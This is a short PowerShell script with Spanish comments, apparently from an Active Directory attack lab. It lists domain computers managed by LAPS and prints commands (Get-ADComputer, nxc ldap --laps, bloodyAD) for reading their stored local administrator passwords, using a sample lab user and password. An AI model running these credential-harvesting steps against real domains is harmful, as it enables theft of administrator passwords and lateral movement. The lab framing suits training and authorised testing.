# === EJECUTAR EN: un miembro del dominio (basta un usuario de dominio) ===
# Localiza los equipos gestionados por LAPS y (con BloodHound) quien puede leer su pass.
$ErrorActionPreference = 'SilentlyContinue'
Import-Module ActiveDirectory

Write-Host "[*] Equipos con LAPS (tienen fecha de expiracion de la pass gestionada):" -ForegroundColor Cyan
Get-ADComputer -LDAPFilter "(ms-Mcs-AdmPwdExpirationTime=*)" -Properties ms-Mcs-AdmPwdExpirationTime |
    Select-Object Name, ms-Mcs-AdmPwdExpirationTime | Format-Table -AutoSize

Write-Host "[i] Quien tiene el derecho de lectura (ReadLAPSPassword) se ve mejor con BloodHound." -ForegroundColor Yellow
Write-Host "[i] Comprobar si TU cuenta puede leer el atributo (intento directo):" -ForegroundColor Yellow
Write-Host "      Get-ADComputer LAPSCLIENT -Properties ms-Mcs-AdmPwd | fl Name,ms-Mcs-AdmPwd"
Write-Host "[i] Desde Kali:" -ForegroundColor Yellow
Write-Host "      nxc ldap DC -d lab.local -u lapsreader -p Lab12345! --laps"
Write-Host "      bloodyAD ... get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd"
